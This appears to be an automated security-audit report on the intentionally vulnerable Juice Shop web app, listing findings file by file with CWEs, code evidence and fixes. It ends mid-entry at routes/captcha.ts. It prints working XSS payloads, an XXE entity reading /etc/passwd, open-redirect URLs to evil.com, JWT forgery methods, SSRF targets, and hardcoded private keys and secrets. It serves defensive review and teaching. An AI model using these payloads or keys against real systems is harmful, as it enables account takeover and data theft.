
## .github/workflows/ci.yml

### [LOW] Remote script downloaded and executed via `curl | sh` without integrity verification
- **File**: `.github/workflows/ci.yml:352`
- **CWE**: CWE-494
- **Evidence**:
```
        - name: "Install Heroku CLI"
          run: curl https://cli-assets.heroku.com/install.sh | sh
```
- **Explanation**: The CI job downloads a shell script from an external server and pipes it directly into `sh` without any checksum, signature, or version pinning. This job (`heroku`) subsequently handles `secrets.HEROKU_API_KEY` and deploys to production/staging Heroku apps. If the external host is compromised (or a dependency of the install script is hijacked), arbitrary code runs in the runner with access to the Heroku API key, allowing an attacker to take over the deployed applications. A pinned release tarball with a verified checksum would eliminate this supply-chain exposure.

### [LOW] Third-party action referenced by mutable tag instead of commit SHA
- **File**: `.github/workflows/ci.yml:198`
- **CWE**: CWE-829
- **Evidence**:
```
        - name: "Publish coverage to Coveralls"
          uses: coverallsapp/github-action@v2
```
- **Explanation**: Every other third-party action in this workflow is pinned to a full commit SHA (e.g. `actions/checkout@3d3c42e5...`, `nick-fields/retry@ad984534...`), but `coverallsapp/github-action@v2` is a mutable tag. If the upstream repository or tag is compromised, a malicious action version would silently execute in this job with `secrets.GITHUB_TOKEN`, enabling token theft or tampering with the repository. The tag should be pinned to a commit SHA like the other actions.

### [LOW] Workflow grants default (potentially write-scoped) GITHUB_TOKEN permissions to all jobs
- **File**: `.github/workflows/ci.yml:1`
- **CWE**: CWE-250
- **Evidence**:
```
name: "CI/CD Pipeline"
on:
  push:
```
- **Explanation**: The workflow defines no top-level or per-job `permissions:` block, so every job (lint, tests, e2e, smoke-test, docker-test, etc.) receives the repository's default GITHUB_TOKEN permissions, which may include write access to repository contents, packages, or issues depending on repo settings. Any compromise of a dependency's install script (`npm ci` runs arbitrary lifecycle scripts from `package.json`) or a hijacked action in any job could then abuse an over-privileged token to modify the repository or publish packages. Declaring `permissions: contents: read` at workflow level (and elevating only where needed) enforces least privilege.

## Dockerfile

### [LOW] Entire build context copied into image, risking inclusion of secrets and source history
- **File**: `Dockerfile:2`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
COPY . /juice-shop
```
- **Explanation**: `COPY .` blindly copies the whole build context into the image, which is then carried into the final distroless stage via `COPY --from=installer /juice-shop .`. If the repository contains files not excluded by a `.dockerignore` (e.g., `.git/` history, `.env` files, `ftp/` data, private keys, or developer-local config), they are baked into the shipped container image and readable by anyone who can pull it. A whitelist-style copy of only the required artifacts (or a verified strict `.dockerignore`) should be used instead.

## ctf.key

### [CRITICAL] Hardcoded secret key committed to source repository
- **File**: `ctf.key:1`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
TRwzkRJnHOTckssAeyJbysWgP!Qc2T
```
- **Explanation**: The file `ctf.key` contains a plaintext secret key (or password) checked into the codebase. Anyone with access to the repository — including insiders, ex-employees, or anyone who obtains a copy via a leaked/cloned/forked repository or CI logs — can read this secret and use it to decrypt data, forge authentication tokens, or impersonate the service it belongs to. Because the secret is committed to version control, it must be considered compromised even if removed later (it remains in git history). Remediation: revoke and rotate the key immediately, store secrets in a secrets manager (e.g., Vault, AWS Secrets Manager) or environment variables injected at runtime, add the file to `.gitignore`, and purge it from git history (e.g., `git filter-repo` / BFG) — noting that rotation is still mandatory since history may already be cloned.

## data/static/securityQuestions.yml

_No vulnerabilities found._

## frontend/src/app/about/about.component.ts

### [HIGH] Stored XSS via `bypassSecurityTrustHtml` on user-supplied feedback comments
- **File**: `frontend/src/app/about/about.component.ts:117-122`
- **CWE**: CWE-79
- **Evidence**:
```ts
feedbacks[i].comment = `<figcaption><p class="feedback-comment">${
  feedbacks[i].comment
}</p><div class="feedback-stars">(${this.stars[feedbacks[i].rating]})</div></figcaption>`
feedbacks[i].comment = this.sanitizer.bypassSecurityTrustHtml(
  feedbacks[i].comment
)

this.galleryRef.addImage({
  src: this.images[i % this.images.length],
  args: feedbacks[i].comment
})
```
- **Explanation**: `feedbacks[i].comment` is user-generated content fetched from the feedback API (`this.feedbackService.find()`). The component interpolates it directly into an HTML string and then explicitly disables Angular's built-in sanitization with `DomSanitizer.bypassSecurityTrustHtml()` before rendering it in the gallery. Any user who can submit a feedback comment containing e.g. `<img src=x onerror=alert(document.cookie)>` achieves stored, persistent JavaScript execution in the browser of every visitor who opens the About page — including administrators — enabling session/token theft, credential harvesting, or actions performed in the victim's session. The correct fix is to render the comment as plain text (Angular's default sanitization) or sanitize the content server-side before trusting it client-side.

## frontend/src/app/administration/administration.component.ts

### [HIGH] Stored XSS via `bypassSecurityTrustHtml` on user-supplied feedback comment
- **File**: `frontend/src/app/administration/administration.component.ts:92`
- **CWE**: CWE-79
- **Evidence**:
```ts
for (const feedback of this.feedbackDataSource) {
  feedback.comment = this.sanitizer.bypassSecurityTrustHtml(feedback.comment)
}
```
- **Explanation**: The feedback `comment` is fully attacker-controlled data (any authenticated user can submit feedback) and is explicitly marked as trusted HTML via `DomSanitizer.bypassSecurityTrustHtml`, which disables Angular's built-in sanitization. When the admin renders the administration table, the raw HTML — including `<img src=x onerror=...>` or `<script>` payloads — executes in the admin's browser context. This enables a classic stored XSS against the administrator: session/cookie theft, actions performed under the admin's identity (e.g., deleting users or feedback via the same API), and privilege escalation. The correct fix is to render the comment as plain text (interpolation) instead of bypassing the sanitizer.

### [MEDIUM] Stored XSS via unescaped, sanitizer-bypassed user email in admin user list
- **File**: `frontend/src/app/administration/administration.component.ts:74`
- **CWE**: CWE-79
- **Evidence**:
```ts
user.email = this.sanitizer.bypassSecurityTrustHtml(`<span class="${this.doesUserHaveAnActiveSession(user) ? 'confirmation' : 'error'}">${user.email}</span>`)
```
- **Explanation**: The user-supplied `email` value is interpolated directly into an HTML string and then marked as trusted with `bypassSecurityTrustHtml`, so any HTML/JavaScript embedded in the email field is rendered raw in the admin's browser. An attacker who registers an account with a malicious payload in the email field (or who can otherwise control this value, e.g., via an insecure profile-update endpoint) achieves stored XSS execution when an administrator views the user administration page. Even where server-side email format validation exists, bypassing the sanitizer removes Angular's defense-in-depth and turns any validation gap into direct script execution in the admin's session.

## frontend/src/app/app.guard.ts

### [HIGH] Authorization decisions based on JWT claims without signature verification (client-side access control bypass)
- **File**: `frontend/src/app/app.guard.ts:38` (used by `AdminGuard` at line 54 and `AccountingGuard` at line 70)
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-602 (Client-Side Enforcement of Server-Side Security)
- **Evidence**:
```ts
tokenDecode () {
  let payload: any = null
  const token = localStorage.getItem('token')
  if (token) {
    try {
      payload = jwtDecode(token)
    } catch (err) {
      console.log(err)
    }
  }
  return payload
}
```
```ts
canActivate () {
  const payload = this.loginGuard.tokenDecode()
  if (payload?.data && payload.data.role === roles.admin) {
    return true
  } else {
    this.loginGuard.forbidRoute()
    return false
  }
}
```
- **Explanation**: `jwtDecode()` merely base64-decodes the JWT payload; it performs **no signature verification**. The token is read from `localStorage`, which is fully attacker-controlled: any user can open the browser console (or use a devtools extension) and set `localStorage.setItem('token', base64(header) + '.' + base64({"data":{"role":"admin"}}) + '.x')` — or even a syntactically valid but unsigned/garbage-signed token, since only decode success is checked, not validity or signature. The `AdminGuard` and `AccountingGuard` will then grant access to all admin/accounting UI routes (e.g., administration, accounting panels), exposing sensitive functionality and data to non-privileged users. This is a broken-access-control flaw unless every protected operation is independently re-authorized server-side; the guard alone provides no real security boundary.

### [LOW] Session token stored in localStorage (theft via any XSS)
- **File**: `frontend/src/app/app.guard.ts:18`
- **CWE**: CWE-522 / CWE-916 (credentials persisted in insecure client-side storage)
- **Evidence**:
```ts
if (localStorage.getItem('token')) {
```
- **Explanation**: The session JWT is persisted in `localStorage`, which is accessible to any JavaScript running in the origin. Unlike an HttpOnly cookie, any XSS vulnerability in the application (or a compromised third-party script) allows an attacker to exfiltrate the token and impersonate the user, including its admin/accounting roles. This is reported as LOW on its own because exploitation requires a separate XSS vector, but it amplifies the impact of any future injection flaw.

## frontend/src/app/app.routing.ts

### [MEDIUM] OAuth access token exposed in URL fragment and passed to component
- **File**: `frontend/src/app/app.routing.ts:262-264`
- **CWE**: CWE-598 (also CWE-200)
- **Evidence**:
```
{
  matcher: oauthMatcher,
  data: { params: (window.location.href).substr(window.location.href.indexOf('#')) },
  component: OAuthComponent
},
...
export function oauthMatcher (url: UrlSegment[]): UrlMatchResult {
  if (url.length === 0) {
    return null as unknown as UrlMatchResult
  }
  const path = window.location.href
  if (path.includes('#access_token=')) {
    return ({ consumed: url })
  }

  return null as unknown as UrlMatchResult
}
```
- **Explanation**: The application routes any URL whose fragment contains `#access_token=` to the `OAuthComponent` and hands it the entire raw URL fragment (`#access_token=...`). This indicates an OAuth 2.0 *implicit flow*, which delivers the bearer access token in the URL fragment. The token is then exposed in browser history, is visible to anyone reading the address bar or screen-sharing, and can leak to third-party hosts via the `Referer` header if any resource is loaded from the page while the fragment is present. An attacker who induces a victim to visit a crafted redirect URL (e.g., via an open redirector or phishing link ending in `#access_token=<stolen-token>` for token replay, or by causing the victim's own token to be sent to an attacker-influenced Referer) can hijack the victim's session. Additionally, `window.location.href.indexOf('#')` returns `-1` when no fragment exists, so `substr(-1)` passes unintended data to the component. A proper authorization-code flow with the token delivered server-side (or at minimum PKCE) should be used instead.

### [MEDIUM] Client-side-only access control: sensitive routes lack authentication guards
- **File**: `frontend/src/app/app.routing.ts:127-129, 147-153, 214-232`
- **CWE**: CWE-602
- **Evidence**:
```
{
  path: 'basket',
  component: BasketComponent
},
...
{
  path: 'order-summary',
  component: OrderSummaryComponent
},
{
  path: 'order-history',
  component: OrderHistoryComponent
},
...
{
  path: 'change-password',
  component: ChangePasswordComponent
},
...
{
  path: 'data-export',
  component: DataExportComponent
},
{
  path: 'last-login-ip',
  component: LastLoginIpComponent
}
```
- **Explanation**: The routing table inconsistently applies `LoginGuard`/`AdminGuard`: routes such as `administration`, `address/*`, and `passkeys` are guarded, while clearly authenticated-user features — basket, order summary, order history, wallet, saved payment methods, change-password, data-export, and last-login-ip — have no `canActivate` guard. This is a client-side-enforcement pattern (CWE-602): an unauthenticated user can navigate directly to these components, which will then issue API calls carrying whatever session state exists. If the backend does not independently enforce authentication/authorization on the corresponding endpoints (which the inconsistent guarding suggests is not uniformly the case), this exposes order data, PII export, and password-change functionality to unauthenticated or cross-user access, e.g. manipulating `order-completion/:id` (line 131, also unguarded) to view other users' order confirmations. Route guards alone must never be the authorization boundary; every backing endpoint must enforce it server-side.

## frontend/src/app/search-result/search-result.component.ts

### [HIGH] DOM XSS via untrusted query parameter bypassing sanitizer
- **File**: `frontend/src/app/search-result/search-result.component.ts:146`
- **CWE**: CWE-79
- **Evidence**:
```ts
let queryParam: string = this.route.snapshot.queryParams.q
...
this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam) // vuln-code-snippet vuln-line localXssChallenge xssBonusChallenge
```
- **Explanation**: The raw `q` query parameter from the URL is passed to `bypassSecurityTrustHtml()` and assigned to `searchValue`, which is rendered as trusted HTML in the component template. An attacker can craft a malicious link such as `https://<host>/#/search?q=<img src=x onerror=alert(document.cookie)>` and send it to a victim; when the victim opens it, the injected script executes in the application's origin, allowing session token theft (the app stores its JWT in `localStorage`, see `isLoggedIn()`), account takeover, or actions performed on the victim's behalf. Using `bypassSecurityTrustHtml` explicitly disables Angular's built-in sanitization, so the payload is never stripped.

### [HIGH] Stored XSS via product descriptions bypassing sanitizer
- **File**: `frontend/src/app/search-result/search-result.component.ts:113`
- **CWE**: CWE-79
- **Evidence**:
```ts
trustProductDescription (tableData: any[]) { // vuln-code-snippet neutral-line restfulXssChallenge
  for (let i = 0; i < tableData.length; i++) { // vuln-code-snippet neutral-line restfulXssChallenge
    tableData[i].description = this.sanitizer.bypassSecurityTrustHtml(tableData[i].description) // vuln-code-snippet vuln-line restfulXssChallenge
  } // vuln-code-snippet neutral-line restfulXssChallenge
} // vuln-code-snippet neutral-line restfulXssChallenge
```
- **Explanation**: Product descriptions fetched from the backend API are marked as trusted HTML with `bypassSecurityTrustHtml()` before being rendered in the product table/cards. Any attacker-controlled content that ends up in a product description (e.g., a malicious product created via the API, or user-supplied content persisted to the product record) will execute as script in every visitor's browser when they view search results. This is a stored XSS: the payload persists server-side and fires for all users browsing the product listing, enabling session hijacking (JWT is kept in `localStorage`), credential theft, or silent privileged actions in the victim's session.

## lib/insecurity.ts

### [CRITICAL] Hardcoded RSA private key allows JWT forgery
- **File**: `lib/insecurity.ts:21`
- **CWE**: CWE-321
- **Evidence**:
```
const privateKey = '-----BEGIN RSA PRIVATE KEY-----\r\nMIICXAIBAAKBgQDNwqLEe9wgTXCbC7+RPdDbBbeqjdbs4kOPOIGzqLpXvJXlxxW8iMz0EaM4BKUqYsIa+ndv3NAn2RxCd5ubVdJJcX43zO6Ko0TFEZx/65gY3BE0O6syCEmUP4qbSd6exou/F+WTISzbQ5FBVPVmhnYhG/kpwt/cIxK5iUn5hm+4tQIDAQABAoGBAI+8xiPoOrA+KMnG/T4jJsG6TsHQcDHvJi7o1IKC/hnIXha0atTX5AUkRRce95qSfvKFweXdJXSQ0JMGJyfuXgU6dI0TcseFRfewXAa/ssxAC+iUVR6KUMh1PE2wXLitfeI6JLvVtrBYswm2I7CtY0q8n5AGimHWVXJPLfGV7m0BAkEA+fqFt2LXbLtyg6wZyxMA/cnmt5Nt3U2dAu77MzFJvibANUNHE4HPLZxjGNXN+a6m0K6TD4kDdh5HfUYLWWRBYQJBANK3carmulBwqzcDBjsJ0YrIONBpCAsXxk8idXb8jL9aNIg15Wumm2enqqObahDHB5jnGOLmbasizvSVqypfM9UCQCQl8xIqy+YgURXzXCN+kwUgHinrutZms87Jyi+D8Br8NY0+Nlf+zHvXAomD2W5CsEK7C+8SLBr3k/TsnRWHJuECQHFE9RA2OP8WoaLPuGCyFXaxzICThSRZYluVnWkZtxsBhW2W8z1b8PvWUE7kMy7TnkzeJS2LSnaNHoyxi7IaPQUCQCwWU4U+v4lD7uYBw00Ga/xt+7+UqFPlPVdz1yyr4q24Zxaw0LgmuEvgU5dycq8N7JxjTubX0MIRR+G9fmDBBl8=\r\n-----END RSA PRIVATE KEY-----'
```
- **Explanation**: The RSA private key used to sign all JWTs (`authorize`, line 54) is embedded in source code. Anyone with access to the source (or the published repository) can sign arbitrary tokens with any payload, e.g. `{"data":{"id":1,"role":"admin"}}`. Since `isAuthorized()` (line 52) and the role checks trust these signatures, this is a complete authentication and authorization bypass: privilege escalation to admin/accounting, impersonation of any user, and forging of `deluxeToken`s (line 150 also derives an HMAC from this same private key). The key must be stored in a secret manager/vault, not in code.

### [HIGH] Open redirect via substring-based allowlist check
- **File**: `lib/insecurity.ts:136`
- **CWE**: CWE-601
- **Evidence**:
```
for (const allowedUrl of redirectAllowlist) {
    allowed = allowed || url.includes(allowedUrl)
}
```
- **Explanation**: `isRedirectAllowed` uses `String.includes` instead of exact/origin matching. Any URL that merely *contains* an allowlisted string passes, e.g. `https://github.com.juice-shop.evil.com/juice-shop/juice-shop`, `https://evil.com?https://github.com/juice-shop/juice-shop`, or `https://github.com/juice-shop/juice-shop/../../evil.com`. An attacker can craft links that pass validation and redirect victims to a phishing/malicious domain after the redirect check, enabling phishing campaigns that appear to originate from the legitimate application.

### [HIGH] Identity taken from unauthenticated client-controlled header
- **File**: `lib/insecurity.ts:93-95`
- **CWE**: CWE-290
- **Evidence**:
```
export const userEmailFrom = ({ headers }: any) => {
  return headers ? headers['x-user-email'] : undefined
}
```
- **Explanation**: The user's email identity is read directly from the `x-user-email` request header with no signature, session binding, or verification against the authenticated JWT. Any caller can set `x-user-email: admin@juice-shop` (or any victim's address) to impersonate arbitrary users in whatever flows consume this helper (e.g. password-reset, profile lookups, deluxe-status checks), leading to account takeover and broken access control.

### [HIGH] JWT signature verification without algorithm pinning (algorithm-confusion / none-alg risk)
- **File**: `lib/insecurity.ts:55`
- **CWE**: CWE-347
- **Evidence**:
```
export const verify = (token: string) => token ? (jws.verify as ((token: string, secret: string) => boolean))(token, publicKey) : false
```
- **Explanation**: `jws.verify` derives the algorithm from the token's own header and only checks the signature — it neither pins the expected algorithm (`RS256`) nor validates registered claims such as `exp`. Because the verification "key" is the RSA public key (a publicly known value, shipped to clients and readable from `encryptionkeys/jwt.pub`), an attacker can craft a token with `alg: HS256` and sign it with the public key itself (classic RS256→HS256 confusion), producing tokens that pass `verify()` and therefore the `isAccounting`/`isDeluxe`/`isCustomer` role checks (lines 154–173). Additionally, tokens signed with the leaked private key never expire on these code paths since `exp` is never checked.

### [HIGH] Hardcoded HMAC secret key
- **File**: `lib/insecurity.ts:42`
- **CWE**: CWE-798
- **Evidence**:
```
export const hmac = (data: string) => crypto.createHmac('sha256', 'pa4qacea4VK9t9nGv7yZtwmj').update(data).digest('hex')
```
- **Explanation**: The HMAC secret is hardcoded in source. Anyone with source access can compute valid HMACs offline, defeating whatever integrity/verification this function provides (e.g. forged verification values or replayed/counterfeited protected data). Secrets must be provisioned from environment/secret storage, not committed to the repository.

### [MEDIUM] Use of broken MD5 hash for security-sensitive hashing
- **File**: `lib/insecurity.ts:41`
- **CWE**: CWE-328
- **Evidence**:
```
export const hash = (data: string) => crypto.createHash('md5').update(data).digest('hex')
```
- **Explanation**: MD5 is cryptographically broken and unsalted; it is used here as the general-purpose hash (in this application, for password storage). Unsalted MD5 passwords can be cracked en masse with rainbow tables/GPU brute force within hours if the user store is leaked, and MD5 collisions enable forged integrity values. Use a memory-hard KDF (bcrypt/scrypt/Argon2) with per-record salts.

### [MEDIUM] Bypassable legacy HTML sanitizer (XSS)
- **File**: `lib/insecurity.ts:59`
- **CWE**: CWE-79
- **Evidence**:
```
export const sanitizeLegacy = (input = '') => input.replace(/<(?:\w+)\W+?[\w]/gi, '')
```
- **Explanation**: The regex only strips a tag name followed by a single non-word char and one word char (e.g. `<img x`), leaving the remainder of the tag intact in many encodings. Payloads such as `<img/src=x onerror=alert(1)>`, `<svg/onload=...>`, `<iframe src=...>`, or attribute-splitting variants survive sanitization. If the "sanitized" output is rendered in a page, stored/reflected XSS is achievable, leading to session theft and actions in the victim's context.

### [LOW] Session cookie set without httpOnly/secure/SameSite attributes
- **File**: `lib/insecurity.ts:192`
- **CWE**: CWE-1004
- **Evidence**:
```
res.cookie('token', token)
```
- **Explanation**: The JWT session token is written to a cookie with default options — no `httpOnly` (readable by any XSS payload), no `Secure` (transmitted over plain HTTP), and no `SameSite` (exposed to CSRF from third-party sites). A single XSS bug therefore yields full session hijacking. Set `res.cookie('token', token, { httpOnly: true, secure: true, sameSite: 'strict' })`.

## lib/utils.ts

### [MEDIUM] SSRF via unrestricted redirect following in server-side download helper
- **File**: `lib/utils.ts:115-138`
- **CWE**: CWE-918
- **Evidence**:
```ts
const download = async (url: string, options: DownloadOptions, redirectsLeft = 10): Promise<Buffer> => {
  return await new Promise((resolve, reject) => {
    const client = url.startsWith('https:') ? https : http
    client.get(url, { agent: options.agent }, (res) => {
      const status = res.statusCode ?? 0
      if (status >= 300 && status < 400 && res.headers.location) {
        res.resume()
        if (redirectsLeft > 0) {
          download(new URL(res.headers.location, url).toString(), options, redirectsLeft - 1).then(resolve, reject)
```
- **Explanation**: The `download`/`downloadToFile` helpers perform server-side HTTP(S) requests and blindly follow up to 10 redirects to any `Location` target supplied by the remote server, with no validation of the redirect destination's scheme, host, or port. If the initial URL is attacker-influenced (or an attacker controls any server in a redirect chain, e.g. via a compromised or MITM'd external host), they can make the application issue requests to internal-only services (cloud metadata endpoints such as `169.254.169.254`, internal admin panels, localhost ports) and return the response body to the attacker, since the final response body is resolved back to the caller. The code also silently allows a protocol downgrade from `https:` to plain `http:` on redirect (the client is re-selected per hop), exposing the fetched content to network interception. There is no allow-listing of destinations and no enforcement that redirects stay on HTTPS.

## lib/xml.ts

### [HIGH] XML External Entity (XXE) injection via enabled entity substitution and DTD loading
- **File**: `lib/xml.ts:35`
- **CWE**: CWE-611
- **Evidence**:
```
const option = libxml2.ParseOption.XML_PARSE_NOENT | libxml2.ParseOption.XML_PARSE_DTDLOAD | libxml2.ParseOption.XML_PARSE_NOBLANKS | libxml2.ParseOption.XML_PARSE_NOCDATA
```
supported by:
```
   21        const { xmlRegisterFsInputProviders } = await dynamicImport('libxml2-wasm/lib/nodejs.mjs')
   22        xmlRegisterFsInputProviders()
```
- **Explanation**: `parseXmlString` parses attacker-supplied XML with `XML_PARSE_NOENT` (substitute entities) and `XML_PARSE_DTDLOAD` (load external DTDs) enabled. Additionally, `xmlRegisterFsInputProviders()` explicitly grants the libxml2 WASM sandbox access to the host filesystem so `file://` URIs resolve. An attacker who controls any XML submitted to this parser can define an external entity, e.g.:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<order><item>&xxe;</item></order>
```

Since entity substitution is enabled, the returned serialized document (`xmlDoc.toString()`) contains the resolved contents of the local file, which is then handed back to the caller and typically reflected to the user — enabling arbitrary local file disclosure (credentials, config files, source code). The same primitive can be pointed at internal HTTP endpoints (`http://169.254.169.254/...`) for SSRF-style attacks against metadata services or internal-only resources. The `vm` context and timeout do not mitigate this: the sandbox only isolates JavaScript execution, while the file/network resolution happens inside the libxml2 WASM module that was deliberately granted host I/O access.

## models/basket.ts

_No vulnerabilities found._

## models/captcha.ts

_No vulnerabilities found._

## models/imageCaptcha.ts

_No vulnerabilities found._

## models/user.ts

### [HIGH] Passwords hashed with fast, unsalted cryptographic hash (weak password storage)
- **File**: `models/user.ts:73`
- **CWE**: CWE-916
- **Evidence**:
```
        password: {
          type: DataTypes.STRING,
          set (clearTextPassword: string) {
            this.setDataValue('password', security.hash(clearTextPassword)) // vuln-code-snippet vuln-line weakPasswordChallenge
          }
        },
```
- **Explanation**: The password setter stores `security.hash(clearTextPassword)`, which in this codebase is a fast, unsalted digest (MD5/SHA-1 family) rather than a purpose-built password hashing scheme (bcrypt/Argon2/PBKDF2). If the `Users` table is leaked (SQL injection elsewhere, backup exposure, etc.), an attacker can crack the hashes at billions of guesses per second with commodity GPU tooling (e.g., Hashcat), recovering user and admin plaintext passwords. Passwords must be hashed with a slow, salted adaptive algorithm.

### [HIGH] Stored XSS via unsanitized user-controlled email field
- **File**: `models/user.ts:59-68`
- **CWE**: CWE-79
- **Evidence**:
```
        email: {
          type: DataTypes.STRING,
          unique: true,
          set (email: string) {
            if (utils.isChallengeEnabled(challenges.persistedXssUserChallenge)) {
              challengeUtils.solveIf(challenges.persistedXssUserChallenge, () => {
                return email?.includes('<iframe src="javascript:alert(`xss`)">') ?? false
              })
            } else {
              email = security.sanitizeSecure(email)
            }
            this.setDataValue('email', email)
          }
        },
```
- **Explanation**: When the `persistedXssUserChallenge` flag is enabled, the email setter persists the raw, attacker-supplied value to the database without any sanitization (`sanitizeSecure` is only applied in the else-branch). A user can register with an email such as `<iframe src="javascript:alert(\`xss\`)">`, which is stored verbatim and executed as script in any authenticated view that renders user emails (admin user-listing pages), leading to session hijacking of administrators or other users.

### [MEDIUM] Stored XSS via bypassable legacy HTML sanitizer on username
- **File**: `models/user.ts:47-54`
- **CWE**: CWE-79
- **Evidence**:
```
        set (username: string) {
          if (utils.isChallengeEnabled(challenges.persistedXssUserChallenge)) {
            username = security.sanitizeLegacy(username)
          } else {
            username = security.sanitizeSecure(username)
          }
          this.setDataValue('username', username)
        }
```
- **Explanation**: In the challenge-enabled configuration, usernames are passed through `security.sanitizeLegacy`, a naive regex/filter-based sanitizer that is known to be bypassable (e.g., via malformed tags, event-handler attribute encoding, or mixed-case/mutation XSS payloads), instead of the robust `sanitizeSecure` path. An attacker registers a username containing a filter-evading payload; the payload is persisted and executes in the browser context of any user viewing the name (profile pages, admin listings), enabling cookie/session theft and actions under the victim's identity. The sanitizer selection should not depend on a challenge flag; the secure sanitizer must always be applied.

## package.json

### [CRITICAL] Authentication bypass via ancient `express-jwt` version
- **File**: `package.json:109`
- **CWE**: CWE-347
- **Evidence**:
```
"express-jwt": "0.1.3",
```
- **Explanation**: `express-jwt@0.1.3` (released ~2013) is pinned exactly, while every other dependency uses a caret range — indicating a deliberately outdated, vulnerable release. This version does not restrict the JWT signing algorithm and delegates verification to the equally ancient `jsonwebtoken@0.4.0`. An attacker can forge a token signed with `alg: none` (or exploit algorithm confusion) and it will be accepted as valid, granting full authentication bypass on every route protected by this middleware: privilege escalation to admin, access to other users' data, and takeover of protected functionality.

### [HIGH] JWT signature verification bypass in `jsonwebtoken@0.4.0`
- **File**: `package.json:122`
- **CWE**: CWE-347
- **Evidence**:
```
"jsonwebtoken": "0.4.0",
```
- **Explanation**: `jsonwebtoken@0.4.0` predates the fix for algorithm restriction: `jwt.verify()` in this version accepts tokens with the `none` algorithm and does not pin the expected algorithm when verifying, so an attacker who obtains any legitimate token (e.g., from the login response) can change the payload (e.g., set `role: "admin"`, arbitrary `email`/`id`) and re-serialize it without a signature. Any code path using this library for session or API-token verification is then fully forgeable, enabling impersonation and privilege escalation.

### [HIGH] XSS bypass via outdated `sanitize-html`
- **File**: `package.json:135`
- **CWE**: CWE-79
- **Evidence**:
```
"sanitize-html": "1.4.2",
```
- **Explanation**: `sanitize-html@1.4.2` (pinned exactly, ~2015) contains numerous known sanitization bypasses fixed in later releases (mutation-XSS via mangled nested markup, insufficient attribute-value handling, incomplete filtering of dangerous protocols/attributes). Any user-supplied HTML sanitized with this version and rendered in a page allows stored or reflected XSS, leading to session hijacking, credential theft, and actions performed in the victim's context.

### [LOW] Outdated security-header middleware `helmet@4.6.0`
- **File**: `package.json:118`
- **CWE**: CWE-693
- **Evidence**:
```
"helmet": "^4.6.0",
```
- **Explanation**: `helmet@4.x` is two major versions behind and sets weaker/outdated defaults (e.g., legacy CSP configuration behavior and headers superseded in helmet 5–8, such as improved `Cross-Origin-*` and COOP/COEP defaults). Applications relying on it receive a reduced set of browser-side mitigations against clickjacking, XSS, and cross-origin attacks compared to the maintained version.

## routes/2fa.ts

### [MEDIUM] TOTP secret stored in plaintext in the database
- **File**: `routes/2fa.ts:129` (also exposed at line 38)
- **CWE**: CWE-312
- **Evidence**:
```
  38    challengeUtils.solveIf(challenges.twoFactorAuthUnsafeSecretStorageChallenge, () => { return user.email === 'wurstbrot@' + config.get<string>('application.domain') })
...
 129      userModel.totpSecret = secret
 130      await userModel.save()
```
- **Explanation**: The TOTP shared secret is persisted unencrypted in the `UserModel` (`user.totpSecret` is read directly from the DB record and compared/used for verification). Anyone who gains read access to the database (SQL injection elsewhere, backup leak, compromised DB credentials) can immediately generate valid TOTP codes for every user with `otplib` and bypass the second factor entirely. The whole point of 2FA as an additional layer is defeated when the second factor's secret sits in cleartext next to the user records; it should be encrypted at rest with a key held outside the database.

### [LOW] Non-constant-time comparison of password hash during 2FA setup/disable
- **File**: `routes/2fa.ts:107` (same pattern at line 152)
- **CWE**: CWE-208
- **Evidence**:
```
 107      if (user.password !== security.hash(password)) {
```
- **Explanation**: The password confirmation for enabling/disabling 2FA is performed with a plain string inequality (`!==`) on the password hash, which short-circuits on the first differing character. This leaks timing information about the stored hash to an attacker who can issue requests against the authenticated `setup`/`disable` endpoints and measure response times, potentially allowing byte-by-byte recovery of the password hash. A constant-time comparison (e.g. `crypto.timingSafeEqual`) should be used.

## routes/appConfiguration.ts

### [MEDIUM] Unauthenticated disclosure of full application configuration
- **File**: `routes/appConfiguration.ts:9-16`
- **CWE**: CWE-200
- **Evidence**:
```
export function retrieveAppConfiguration () {
  return (_req: Request, res: Response) => {
    const safeConfig = structuredClone(config.util.toObject(config))
    if (safeConfig.application?.chatBot) {
      delete safeConfig.application.chatBot.llmApiUrl
    }
    res.json({ config: safeConfig })
  }
}
```
- **Explanation**: The route handler serializes the *entire* runtime configuration object (`config.util.toObject(config)`) and returns it in the HTTP response with no authentication or authorization check (no auth middleware is applied and `_req` is never inspected). Any unauthenticated client can retrieve the complete application configuration, which typically includes internal infrastructure details (SMTP/mailer settings, server ports, recaptcha keys, chatbot/LLM settings, feature flags, custom endpoints). The developer clearly recognized that the config contains sensitive values — `llmApiUrl` is explicitly stripped — but the redaction is a blocklist of a single key. Any other secret-bearing keys present in the config (e.g., API keys, internal hostnames, mail server credentials) are leaked verbatim. An attacker uses this information to map the internal architecture, identify internal services/hosts for further attacks (e.g., SSRF targets), and discover hidden features or endpoints. The fix is to serve an explicit allowlist of public settings rather than cloning and partially redacting the whole config, and to restrict the endpoint if it is intended for administrators only.

## routes/basket.ts

### [HIGH] Insecure Direct Object Reference — baskets of other users retrievable without ownership check
- **File**: `routes/basket.ts:18-19`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ts
const id = req.params.id
const basket = await BasketModel.findOne({ where: { id }, include: [{ model: ProductModel, paranoid: false, as: 'Products' }] })
```
- **Explanation**: The route takes the basket identifier directly from the URL (`req.params.id`) and looks it up with `BasketModel.findOne({ where: { id } })` without ever verifying that the basket belongs to the currently authenticated user (no comparison against `security.authenticatedUsers.from(req)` / `user.bid` for an authorization decision). Any authenticated (or even unauthenticated, if the route is not protected by an auth middleware — nothing in this file enforces one) attacker can simply iterate `/rest/basket/1`, `/rest/basket/2`, ... and read the full contents — product names and quantities — of every other customer's basket. The code even acknowledges the flaw: the `challengeUtils.solveIf(challenges.basketAccessChallenge, ...)` block explicitly detects when a user requests a basket whose id differs from their own (`user?.bid != parseInt(id, 10)`), yet still returns the fetched basket via `res.json(...)` instead of denying access. Additionally, `paranoid: false` in the include means soft-deleted products are also leaked. Impact: unauthorized disclosure of other users' shopping data (broken object-level authorization).

## routes/captcha.ts

### [MEDIUM] CAPTCHA answer disclosed to the client, making the CAPTCHA trivially bypassable
- **File**: `routes/captcha.ts:31`
- **CWE**: CWE-804
- **Evidence**:
```ts
